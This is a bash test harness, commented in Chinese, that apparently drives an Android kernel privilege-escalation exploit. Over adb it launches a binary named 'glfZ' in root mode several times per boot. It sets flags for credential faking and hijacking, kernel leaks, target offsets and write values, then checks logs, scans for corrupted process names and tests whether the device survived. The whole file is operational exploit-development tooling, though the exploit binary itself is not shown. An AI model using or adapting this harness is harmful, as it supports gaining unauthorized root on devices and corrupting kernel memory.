#!/bin/bash
# 一次开机内连跑 N 次 comm 身份测试（该配置落地也不崩 ⇒ 不受 churn 限制）
# 用法: burst_comm.sh [N=6]
cd "$(dirname "$0")/../.." || exit 1
N=${1:-6}; DEV=192.168.31.142:5555; LOG=tmp/root/burst_comm.log
E=$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh | tr ' ' '\n' | grep -vE '^G12_(T2_DELAY|CREDHIJACK|OWNER_TASK|LM_WAITER|LAND_PROBE|LM_FAKE|CRED_REAL|CREDHACK|WRITE_VAL|TGT_REL)' | tr '\n' ' ')
for i in $(seq 1 30); do adb connect $DEV >/dev/null 2>&1
  U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "${U:-}" ] && [ "$U" -gt 130 ] 2>/dev/null && break; sleep 10; done
echo "===== burst $(date +%H:%M:%S) uptime=$U N=$N =====" >> $LOG
for k in $(seq 1 $N); do
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
  timeout 15 adb -s $DEV shell 'rm -f /data/local/tmp/gl12.log' >/dev/null 2>&1
  sleep 1
  timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E G12_T2_DELAY=500 G12_FAKE_CRED_LOW=1 G12_TGT_REL=0x8b8 G12_LM_FAKE2=1 G12_TREE_ROOT=1 G12_LEAK_IN_W=1 G12_TASK_FROM_CUR=1 G12_MMAP_EV=1 G12_COMM_SELF_CHECK=1 G12_WRITE_VAL=0 nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1
  for _w in $(seq 1 14); do sleep 1
    grep -qa trig-ret /dev/null 2>/dev/null
    R=$(timeout 6 adb -s $DEV shell 'grep -ac "trig-ret" /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r')
    [ "${R:-0}" != "0" ] && break
  done
  sleep 2
  ST=$(timeout 10 adb -s $DEV shell 'grep -aE "trig-ret|fv-done" /data/local/tmp/gl12.log 2>/dev/null|tail -2|tr "\n" "|"' 2>/dev/null|tr -d '\r')
  TGT=$(timeout 10 adb -s $DEV shell 'grep -a fakecredlow /data/local/tmp/gl12.log 2>/dev/null|tail -1' 2>/dev/null|tr -d '\r')
  CM=$(timeout 12 adb -s $DEV shell 'grep -aE "selfcomm|maincomm" /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  echo "      comm: $CM" >> $LOG
  BAD=$(timeout 20 adb -s $DEV shell 'for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); case "$c" in ""|*[![:print:]]*) [ -n "$c" ] && echo "${p#/proc/}:$(printf %s "$c"|od -An -tx1|head -1)";; esac; done' 2>/dev/null|tr -d '\r'|head -3)
  echo "  [$k] $ST" >> $LOG
  echo "      tgt: $TGT" >> $LOG
  if [ -n "$BAD" ]; then echo "  ★★★ GARBAGE-COMM: $BAD" | tee -a $LOG; break; fi
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
done
ping -c1 -W2 192.168.31.142 >/dev/null 2>&1 && echo "  存活=yes" >> $LOG || echo "  存活=no" >> $LOG
